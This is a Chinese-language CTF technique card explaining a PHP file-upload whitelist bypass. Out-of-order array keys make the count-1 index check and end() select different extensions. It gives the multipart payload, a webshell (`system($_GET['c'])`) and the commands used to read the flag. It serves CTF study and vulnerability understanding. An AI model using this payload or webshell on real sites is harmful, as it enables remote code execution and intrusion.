---
id: php-array-key-order-count-vs-end-upload-bypass
name: PHP 上传白名单绕过：$filename[count-1] 下标 与 end() 插入序错位
description: 上传点扩展名白名单用「数字下标 $filename[count-1]」判断、落盘扩展名却用「插入序 end($filename)」时，用乱序数组键提交（upfile[1]=合法后缀 & upfile[0]=危险后缀）让两者指向不同元素。
tags: [web, harvested]
stage: search
domain: [web]
phase: expert
source: harvested
imported_at: 2026-12-02
---

# PHP 上传白名单绕过：$filename[count-1] 下标 与 end() 插入序错位

## 触发信号
- 上传点源码里，扩展名校验和落盘扩展名用了**两种取法**：
  ```php
  if(!in_array($filename[count($filename)-1], $this->allow_ext)) return error();  // 数字下标
  $ext = end($filename);                                                          // 插入序最后一个
  ```
- `$filename` 来自 `$_POST['upfile']`（或 `explode('.', $_FILES['upfile']['name'])`），且 PHP 保留数组插入序。

## 步骤
1. 解密/读到真实源码，确认「白名单用 `count-1` 下标、落盘用 `end()`」这一对错位（别照抄 WP）。
2. 用乱序键提交 POST 数组，让 `count-1` 和 `end()` 指向不同元素：
   ```
   multipart 表单：
     upfile[1] = jpg      # 插入序第一个，白名单 $filename[count-1] = $filename[1] = 'jpg' 放行
     upfile[0] = php      # 插入序最后一个，落盘 end($filename) = 'php'
     文件字段 upfile: filename=shell.php, content=<?php system($_GET['c']); ?>
   ```
   PHP 解析后 `$_POST['upfile']` 保持插入序 `[1=>'jpg', 0=>'php']`。
3. 逐段黑名单 `foreach` 检查 'jpg'、'php' 都无非法字符 → 通过；白名单看 `$filename[1]`='jpg' → 通过；落盘 `end()`='php' → 存成 `.php`。
4. 上传成功，响应里 `alt`（= `current()` 插入序第一个）显示 jpg，但落盘路径是 `.php`——这一反差正是漏洞本身。
5. webshell 必须收参数（`system($_GET['c'])`），写死命令无法交互；`ls /` 再 `cat /flag*`。

## 证据
- 本次上传返回 `upload/<uniqid>.php`，`ls /` 见 `flag_<md5>` 随机名文件，`cat /flag*` 拿到动态 flag。

## 坑
- **白名单与落盘是两种取法**：`count-1` 是「按下标取最后一个」，`end()` 是「按插入序取最后一个」；乱序键让它们错位，别把它们当成同一个「最后一段」。
- **别照抄存档 WP**：流传的 WP 说类里有 `count($name)==1` 判断，解密真实源码后证实没有——那是对 `$_FILES[..]['error']` 的单文件检查，拦的是 `$_FILES` 不是 `$_POST`。解密源码再确认机理。
- **webshell 要收参数**：`system($_GET['c'])`，别写死 `system('id')`。
- **flag 文件名随机**：`/flag_<md5>` 不是 `/flag`，先 `ls /` 再 `cat /flag*`。
